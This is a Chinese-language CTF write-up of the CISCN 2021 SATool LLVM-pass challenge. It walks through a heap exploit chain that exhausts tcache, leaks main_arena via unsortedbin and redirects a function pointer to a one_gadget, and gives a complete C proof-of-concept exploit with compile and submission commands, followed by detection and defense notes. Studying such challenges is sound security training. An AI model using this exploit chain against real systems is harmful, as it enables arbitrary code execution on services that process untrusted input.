---
id: ctf-pwn-llvm-pass-satool-heap-list-stealkey-leak-fakekey-onegadget
title: CISCN 2021 SATool LLVM Pass PWN：save/takeaway/stealkey/fakekey/run 堆链表操作，tcache 耗尽取 unsortedbin 泄 main_arena，fakekey 偏移把 *heap_ptr 改成 one_gadget
type: scenario
domain: ctf
path: ctf/pwn
technique: llvm-pass-satool-heap-chain-stealkey-onegadget
aliases:
- CISCN 2021 SATool
- LLVM PASS PWN 二
- B4ckDo0r 函数
- save takeaway stealkey fakekey run
- SAPass.so
- opt -load 堆题
- main_arena 泄露 one_gadget
tags:
- pwn
- llvm
- pass
- heap
- tcache
- unsortedbin
- one-gadget
- ctf
- ciscn
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V802
  verified_at: '2026-11-15T06:17:50+08:00'
  notes: 已对照原文全文与22张本地截图核对：图06/07 pass 注册 sub_1930 与 vtable off_203D30（末项 runOnFunction）、图08/09/10 B4ckDo0r 长度8与 QWORD 小端校验、图13/14 save malloc(0x18)+链表头插+两个参数 memcpy、图15 takeaway heap_ptr=heap_ptr[2]、图16 stealkey byte_204100=*heap_ptr、图17/18 fakekey 类型ID13取SExtValue 并同时加 byte_204100/*heap_ptr、图19 run (*heap_ptr)()、图20 tcache 0x20 7块+unsortedbin、图21 main_arena+112 与 0x1ecbf0、图22 本地 libc-2.31 执行 id 成功；exp 8 次 save（最后一次空第一参）、fakekey(-0x1090f2) 与原文一致。dedup 除自身外均 related/new，dup-scan 无 pair；附件 libc-2.27 与本地 2.31 偏移差异卡片已注明。未验证点：远程 libc-2.27 偏移与 one_gadget 约束未复现
---

## 一句话结论

CISCN 2021 SATool 的 `SAPass.so` 在 `runOnFunction` 中只处理名为 `B4ckDo0r` 的函数，并识别其内部对 `save`/`takeaway`/`stealkey`/`fakekey`/`run` 的调用：`save` 分配 0x18 字节堆块、把两个常量参数写入并挂到全局链表 `heap_ptr`；`takeaway` 让 `heap_ptr = heap_ptr[2]` 并释放；`stealkey` 把 `*heap_ptr` 抄到全局 `byte_204100`；`fakekey` 把 `byte_204100` 与 `*heap_ptr` 同时加上其整数参数；`run` 执行 `(*heap_ptr)()`。用 7 次 `save` 耗尽 tcache 0x20，第 8 次带空第一参数让 `*heap_ptr` 取自 unsortedbin 的 `main_arena+112`（libc 地址），`stealkey` 抄出后 `fakekey(-偏移)` 把它调成 one_gadget，`run` 即执行 shell。

## 原理

- **题目形态**：服务接收 bitcode 的 base64，解码后运行 `./opt -load ./SAPass.so -SAPass ./exp.bc`。`SAPass.so` 是自定义 pass，漏洞在其重写的 `runOnFunction`（`Pass` 虚表最后一项）。
- **入口筛选**：`runOnFunction` 用 `llvm::Value::getName()` 取每个函数名，要求长度为 8 且 QWORD 内容等于小端序 `B4ckDo0r`（`'r0oDkc4B'`）；只有 `B4ckDo0r` 函数内部调用的东西才会被处理。
- **识别的五个功能**（按调用名 `std::string::compare` 分派）：
  - `save(a,b)`：`malloc(0x18)` 新块，`chunk[2] = heap_ptr`（旧链表头），`heap_ptr = chunk`，再把两个常量参数按长度 `memcpy` 到 `chunk[0]`、`chunk[1]` 区域；即每次 save 都往全局链表头插一个 0x18 块。
  - `takeaway(c)`：`heap_ptr = (_QWORD *)heap_ptr[2];` 并释放相关块，相当于回退链表。
  - `stealkey()`：满足参数/长度条件后执行 `byte_204100 = *heap_ptr;`，把当前链表头节点的第一个 QWORD 抄到全局 `byte_204100`。
  - `fakekey(d)`：取整数常量参数 `SExtValue`，执行 `byte_204100 = byte_204100 + d; *heap_ptr = *heap_ptr + d;`。
  - `run()`：把栈上至多 9 个 QWORD 作为参数调用 `(*heap_ptr)()`。
- **为什么能泄 libc**：`save` 只 malloc 不 free，重复调用会消耗堆分配器里的空闲块。程序初始 tcache 0x20 bin 有 7 个空闲块，7 次 `save` 把它们用完；第 8 次 `save` 时 malloc 从 unsortedbin 取块，而 unsortedbin 中空闲块的 `fd` 指针指向 `main_arena+112`（libc 地址）。此时若 `save` 的第一个参数为空串（memcpy 长度为 0，不覆盖块首），`*heap_ptr` 就保留该 libc 指针。
- **为什么能改函数指针**：`stealkey` 把这个 libc 指针写到全局 `byte_204100`，`fakekey` 再把 `byte_204100` 与 `*heap_ptr` 同时加上同一个偏移。选取 `d = one_gadget - (main_arena+112 的 libc 偏移)`，`*heap_ptr` 就变成 one_gadget 地址；最后 `run` 调用 `(*heap_ptr)()` 触发。
- **偏移计算**：原文在 libc-2.31 下测得 `main_arena+112` 的偏移为 `0x1ecbf0`，one_gadget 取 `0xe3afe`，差值 `0x1090f2`，因此 `fakekey(-0x1090f2)`。题目附件实际带有 libc-2.27，远程需按对应 libc 重新计算差值；one_gadget `0xe3afe` 的约束（`r15`/`r12` 为 NULL）在该调用上下文满足。
- **调试方法**：`gdb /bin/opt`，`set args -load ./SAPass.so -SAPass ./exp.bc`，符号表被剥离时先在 `pass` 注册处（`sub_1930` → `off_203D30` 虚表）定位 `runOnFunction`，断点下在 `SAPass.so` 加载基址 + 反汇编偏移（如 0x1A14）处，单步结合静态伪代码确认调用名分派。
- **IR 侧约束**：`save` 需要 2 个参数（否则 pass 内部计算 bundle 操作数数量不等于 2 直接退出），`takeaway`/`fakekey` 需要 1 个参数，`fakekey` 的参数必须是整型常量（类型 ID 13 才取 `SExtValue`，否则为 0）；编译用 `clang-8 -S -emit-llvm exp.c -o exp.ll`。

## 触发条件

- 服务把攻击者可控的 bitcode 交给 `opt -load SAPass.so -SAPass` 执行，且 pass 存在上述未校验的堆链表/函数指针逻辑。
- 攻击者能定义名为 `B4ckDo0r` 的函数并在其中调用 `save`/`takeaway`/`stealkey`/`fakekey`/`run`。
- 进程堆状态允许耗尽 tcache（初始 tcache 0x20 有 7 个空闲块）；目标 libc 版本已知或可猜测（附件自带 libc）。
- 有可用 one_gadget，且其寄存器约束在当前 `run` 调用上下文满足。

## 利用步骤

1. 逆向 `SAPass.so`：找 `pass` 注册（`sub_1930`）→ 虚表 `off_203D30` → 最后一项 `runOnFunction`；确认 `B4ckDo0r` 名称校验与五个功能分派。
2. 写 `exp.c`：定义 `B4ckDo0r`，先连续 7 次 `save("z1r0","z1r0")` 消耗 tcache 0x20 空闲块，第 8 次 `save("", "z1r0")` 取 unsortedbin 块且不覆盖块首 libc 指针。
3. `stealkey()` 把 `main_arena+112` 抄到 `byte_204100`。
4. 按目标 libc 计算 `main_arena+112` 偏移与 one_gadget 偏移，`fakekey(delta)` 把 `*heap_ptr` 调成 one_gadget。
5. `run()` 执行 `(*heap_ptr)()` 拿 shell；本地用 gdb 在 `SAPass.so` 基址 + 偏移下断确认各步内存值。

## PoC

```c
#include <stdio.h>

void save(char *a, char *b){}
void takeaway(char *c){}
void stealkey(){}
void fakekey(int d){}
void run(){}

int B4ckDo0r(){
    save("z1r0", "z1r0");
    save("z1r0", "z1r0");
    save("z1r0", "z1r0");
    save("z1r0", "z1r0");
    save("z1r0", "z1r0");
    save("z1r0", "z1r0");
    save("z1r0", "z1r0");
    save("", "z1r0");        /* 第 8 次：取 unsortedbin，保留 main_arena+112 */
    stealkey();              /* byte_204100 = *heap_ptr = libc 指针 */
    fakekey(-0x1090f2);      /* libc-2.31：0x1ecbf0 - 0xe3afe */
    run();                   /* (*heap_ptr)() -> one_gadget */
    return 0;
}
```

编译与提交：

```bash
clang-8 -S -emit-llvm exp.c -o exp.ll
./opt -load ./SAPass.so -SAPass ./exp.ll
# 远程：将 exp.bc/exp.ll 的 base64 发送给服务
```

偏移需按目标 libc 调整；原文最终在本地 libc-2.31 下执行 `run()` 后 `id` 输出 `uid=1000(ubuntu)`，验证 shell 成功。

## 变体与关联

- 同系列 LLVM PASS PWN（强网杯 2022 yakagame）走的是有符号下标越界写相邻全局指针的路线，见 [[ctf-pwn-llvm-pass-signed-char-weaponlist-negative-index-pointer-overwrite]]；两题都从 `runOnFunction` 虚表入口逆向、用 `.ll` 函数名驱动 pass 逻辑。
- tcache 耗尽后从 unsortedbin 取块泄 `main_arena` 的通用堆技巧，见 [[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]、[[ctf-pwn-uaf-low4byte-next-fake-unsorted-overlap-freehook]]。
- one_gadget 的寄存器约束满足问题可参考 [[binary-pwn-heap-digtal-bomb-offby-null-einharjar-tcache-strlen-got-onegadget]]。
- 若 pass 提供的是任意写而非仅加法，可直接改 GOT/`__free_hook`；本题只能用 `fakekey` 做相对偏移，因此依赖 libc 地址先泄露。

## 检测与防御

- 防御：不要对不可信 bitcode 运行带副作用的自定义 pass；必须运行时放进沙箱并限制内存/系统调用。
- 防御：pass 中不要实现「按函数名触发任意堆操作/函数调用」的后门式逻辑；对参数数量、类型、名字做白名单。
- 防御：编译 opt 与 pass 时开启 PIE/ASLR，或在启动时对 libc 地址做随机化（qemu 等环境下注意无 ASLR 的影响）。
- 检测：bitcode 中出现名为 `B4ckDo0r` 的函数及 `save`/`takeaway`/`stealkey`/`fakekey`/`run` 调用序列；异常多的 `save` 调用（耗尽 tcache）。
- 检测：pass 内存在 `(*heap_ptr)()` 之类未校验函数指针调用、把堆内容拷到全局再用于偏移计算的可疑代码。
